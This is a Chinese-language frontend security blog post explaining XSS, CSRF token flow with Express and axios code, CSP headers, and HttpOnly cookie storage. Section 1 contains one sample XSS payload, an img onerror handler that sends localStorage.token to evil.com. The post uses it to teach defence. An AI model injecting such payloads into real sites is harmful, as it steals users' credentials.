---
public: true
slug: frontend-security-xss-csrf-csp
layout: ../../layouts/BlogPost.astro
title: 前端安全重點整理：XSS、CSRF、CSP 與登入憑證放哪裡
createdAt: 1796555188070
updatedAt: 1796630235085
tags:
  - Browser
  - Blog
heroImage: /placeholder-hero.png
---

> 前端安全的四個主題 —— XSS、CSRF、CSP、登入憑證放哪裡 —— 其實在回答同一個問題：壞人想拿使用者的身分做事，他從哪裡進來、我們怎麼擋。這篇把四者串成一條防線，並標出每一道防線成立的前提。

## 總覽

| 攻擊／防線 | 壞人在做什麼 | 主要防法 |
|---|---|---|
| **XSS** | 把自己的程式碼塞進你的頁面執行 | React 預設跳脫、DOMPurify、CSP |
| **CSRF** | 在他的網站借用使用者的 cookie 發請求 | SameSite＋CSRF token |
| **CSP** | 不是攻擊，是防線 | 限制頁面能執行哪些來源 |
| **憑證存放** | 決定壞人進來後偷不偷得走 | HttpOnly cookie |

串起來：

- XSS → CSP 擋第二層 → HttpOnly 讓他偷不到憑證（補充：偷不走，但頁面開著的期間他仍能以使用者身分操作）
- CSRF → SameSite 擋大部分，CSRF token 補剩下的

## 1. XSS（跨站腳本攻擊）

頁面把使用者輸入「當成程式碼」顯示，壞人的程式就會在別人的瀏覽器執行。例如暱稱設成：

```html
<img src="x" onerror="fetch('https://evil.com?c=' + localStorage.token)">
```

**怎麼擋**

1. React 預設把 `{userName}` 當純文字顯示，不會執行。
2. 小心破口：`dangerouslySetInnerHTML`、`href={userInput}`（可能是 `javascript:` 開頭）、第三方套件。真的要顯示 HTML，先用 DOMPurify 過濾。（補充：React 19 會擋 `javascript:` URL，16.9～18 只會警告；只涵蓋 React 管理的 URL 屬性，自己寫 `window.location = userInput` 不在保護內）
3. 加第二道防線：CSP。

## 2. CSRF（跨站請求偽造）

使用者已登入 bank.com，再打開 evil.com；evil.com 偷偷送出轉帳請求，瀏覽器會自動帶上 bank.com 的 cookie（補充：前提是 cookie 沒有 SameSite 限制；Chromium 對未標 SameSite 的 cookie 預設當 Lax，Safari、Firefox 預設不同，所以要明確設定）。壞人**看不到** cookie，只是**借用**。

**SameSite**：cookie 設 `Lax` 或 `Strict`，跨站發出的 POST 就不帶這個 cookie。（補充：Lax 在頂層導覽的 GET 仍會帶，所以 GET 不能有副作用；SameSite 看的是 site 不是 origin，`evil.bank.com` 對 `bank.com` 算 same-site，子網域被攻破時擋不住）

### CSRF token：三步才會到後端

token 要走完三步：後端發給前端 → 前端讀出來放進請求標頭 → 後端比對。壞人卡在第二步。

**第一步：後端發 token**

登入時發兩個 cookie，差別在 HttpOnly：

```ts
// bank.com 後端（Express）
import crypto from 'crypto';

app.post('/login', (req, res) => {
  // ① 登入憑證：HttpOnly，JavaScript 讀不到
  res.cookie('session', 'user123', { httpOnly: true, secure: true, sameSite: 'lax' });

  // ② CSRF token：刻意不設 HttpOnly，讓 bank.com 自己的 JavaScript 讀得到
  const csrfToken = crypto.randomBytes(16).toString('hex');
  res.cookie('csrf_token', csrfToken, { httpOnly: false, secure: true, sameSite: 'lax' });

  res.json({ ok: true });
});
```

**第二步：前端把 token 放進請求標頭**

瀏覽器只會自動帶 cookie，不會自動帶標頭，所以這一步一定要前端程式主動做：

```ts
// bank.com 前端
function getCsrfToken(): string {
  const match = document.cookie.match(/(?:^|; )csrf_token=([^;]+)/);
  return match ? decodeURIComponent(match[1]) : '';
}

await fetch('/transfer', {
  method: 'POST',
  credentials: 'include',
  headers: {
    'Content-Type': 'application/json',
    'X-CSRF-Token': getCsrfToken(),   // ← token 就是這樣帶過去的
  },
  body: JSON.stringify({ to: '朋友', amount: '100' }),
});
```

（補充：正規表達式前面的 `(?:^|; )` 是為了只比對完整的 cookie 名稱，避免 `xcsrf_token=` 這類名稱也被抓到）

實際送出的請求長這樣：

```
POST /transfer
Cookie: session=user123; csrf_token=a8f3c1e9   ← 瀏覽器自動帶
X-CSRF-Token: a8f3c1e9                         ← 前端程式主動放
```

**第二步的實務做法：用 axios 攔截器統一加**

每個請求都手寫標頭容易漏，實務上在 axios 的請求攔截器統一處理。所有經過這個 instance 的請求，送出前都會先跑一次攔截器：

```ts
import axios from 'axios';

export const api = axios.create({
  baseURL: '/api',
  withCredentials: true,   // 跨 origin 時才需要；讓瀏覽器帶上 cookie
});

api.interceptors.request.use((config) => {
  const method = (config.method ?? 'get').toLowerCase();

  // 只有會改變資料的請求才需要 token；GET 本來就不該有副作用
  if (!['get', 'head', 'options'].includes(method)) {
    config.headers.set('X-CSRF-Token', getCsrfToken());
  }
  return config;
});

// 之後所有呼叫都不用再管 token
await api.post('/transfer', { to: '朋友', amount: '100' });
```

幾個重點：

- **每次請求都重新讀 cookie**，不要在模組載入時讀一次就存起來。重新登入後後端可能換發新的 token，存起來的舊值會讓請求被擋。
- **只對 POST／PUT／PATCH／DELETE 加**。後端也只檢查這些方法，前提是 GET 不做任何修改。
- 攔截器必須 `return config`，否則請求不會送出。

（補充：axios 其實內建這個功能，不寫攔截器也行：`axios.create({ withCredentials: true, xsrfCookieName: 'csrf_token', xsrfHeaderName: 'X-CSRF-Token' })`。預設名稱是 `XSRF-TOKEN`／`X-XSRF-TOKEN`，名稱不同要自己指定；它預設只對同源請求自動帶，API 在不同 origin 時，1.6.0 之後要另設 `withXSRFToken: true`。自己寫攔截器的好處是規則看得見，例如只對特定方法加）

**第三步：後端比對**

```ts
function verifyCsrf(req, res, next) {
  const fromCookie = req.cookies.csrf_token;      // 瀏覽器自動帶來的
  const fromHeader = req.headers['x-csrf-token']; // 前端程式主動放的
  if (!fromCookie || fromCookie !== fromHeader) {
    return res.status(403).json({ error: 'CSRF token 不符' });
  }
  next();
}

app.post('/transfer', verifyCsrf, (req, res) => { /* 執行轉帳 */ });
```

兩個值一樣，代表發請求的程式讀得到 bank.com 的 cookie，也就是 bank.com 自己的頁面（這個推論的前提見下方「限制」）。

### 壞人為什麼拿不到 token

同源政策規定壞人可以叫瀏覽器「送出」請求，但不能「讀取」bank.com 的東西（補充：前提是 bank.com 沒有用 CORS 對任意來源開放讀取）。

```html
<!-- evil.com 的頁面 -->
<script>
  // 招式一：讀 cookie → 只拿得到 evil.com 自己的，看不到 bank.com 的
  document.cookie;

  // 招式二：HTML 表單 → 不能加自訂標頭，X-CSRF-Token 送不出去 → 403

  // 招式三：fetch 加自訂標頭 → 瀏覽器先送預檢請求（OPTIONS）
  // bank.com 沒允許 evil.com → 正式請求根本不送；就算送了，亂猜的值也對不上 → 403
  fetch('https://bank.com/transfer', {
    method: 'POST', credentials: 'include',
    headers: { 'X-CSRF-Token': '亂猜的' },
  });
</script>
```

| 請求的部分 | 誰放進去 | evil.com 能做到嗎 |
|---|---|---|
| `Cookie: session=...` | 瀏覽器自動 | 能借用，所以才需要防護 |
| `Cookie: csrf_token=...` | 瀏覽器自動 | 能借用，但沒用 |
| `X-CSRF-Token: ...` | bank.com 的程式主動讀 cookie 再放 | 不能：讀不到值，表單也加不了標頭 |

### 限制

- 網站有 XSS 漏洞時，token 也會被讀走。token 防的是「外面的人借用身分」，擋不住「已經混進來的人」。
- 「兩個值一樣就一定是 bank.com 自己的頁面」有前提（補充：cookie 範圍依 domain／path，不是同源政策；子網域被攻破時，攻擊者能替整個網域寫入 cookie（cookie tossing）讓兩個值一樣。可改用簽章版 token 以 HMAC 綁定 session，或 cookie 名稱加 `__Host-` 前綴禁止子網域寫入）

**類比**：cookie 像身上的制服，誰推你進銀行你都穿著；token 是要親口報出制服口袋裡紙條上的號碼。壞人推得動你，看不到紙條。

## 3. CSP（Content Security Policy）

後端在回應標頭告訴瀏覽器「這個頁面只能執行這些來源的東西」：

```
Content-Security-Policy: script-src 'self' https://cdn.trusted.com; object-src 'none'; frame-ancestors 'none'
```

- 腳本只能來自自己的網域和指定網址，其他一律不執行（補充：白名單來源本身要可信，允許的 CDN 若有 JSONP 端點就能繞過；較穩的做法是 nonce＋`'strict-dynamic'`）
- 預設擋掉內嵌腳本，這是最常被利用的方式（補充：前提是有設 `script-src` 或 `default-src` 且沒有 `'unsafe-inline'`；`onerror=` 這類行內事件也會被擋，正好對應第 1 節的範例）
- Next.js 要配合每次請求產生的 nonce，因為框架本身會產生內嵌腳本（補充：代價是頁面必須動態渲染，靜態產生或被 CDN 快取的頁面用不了；上面那條政策只是示意，直接套在 Next.js 會擋掉框架自己的腳本）
- `frame-ancestors 'none'` 禁止頁面被別人用框架嵌入，防點擊劫持（補充：只能用回應標頭設定，寫在 `<meta>` 無效）

## 4. 憑證放 localStorage 還是 HttpOnly cookie

| | localStorage | HttpOnly cookie |
|---|---|---|
| JS 讀得到嗎 | 能 | 不能 |
| 遇到 XSS | 直接被偷走 | 偷不走（補充：但仍可在頁面開著時被冒用） |
| 遇到 CSRF | 不受影響 | 會被借用，要搭配 SameSite |

選 HttpOnly cookie，再加上：

- `Secure`：只走 HTTPS
- `SameSite=Lax/Strict`：擋 CSRF
- 短效期：存取憑證幾分鐘就過期，用刷新憑證換新的

**理由**：XSS 很難完全防住（第三方套件、廣告腳本都可能出問題），CSRF 用 SameSite 就能擋掉大部分。寧可防好防的那個，也不要讓最難防的那個直接偷走憑證。（補充：HttpOnly 擋的是「把憑證帶走、離線長期使用」，不是「當下冒用身分」；XSS 本身仍要靠跳脫、過濾與 CSP 擋）
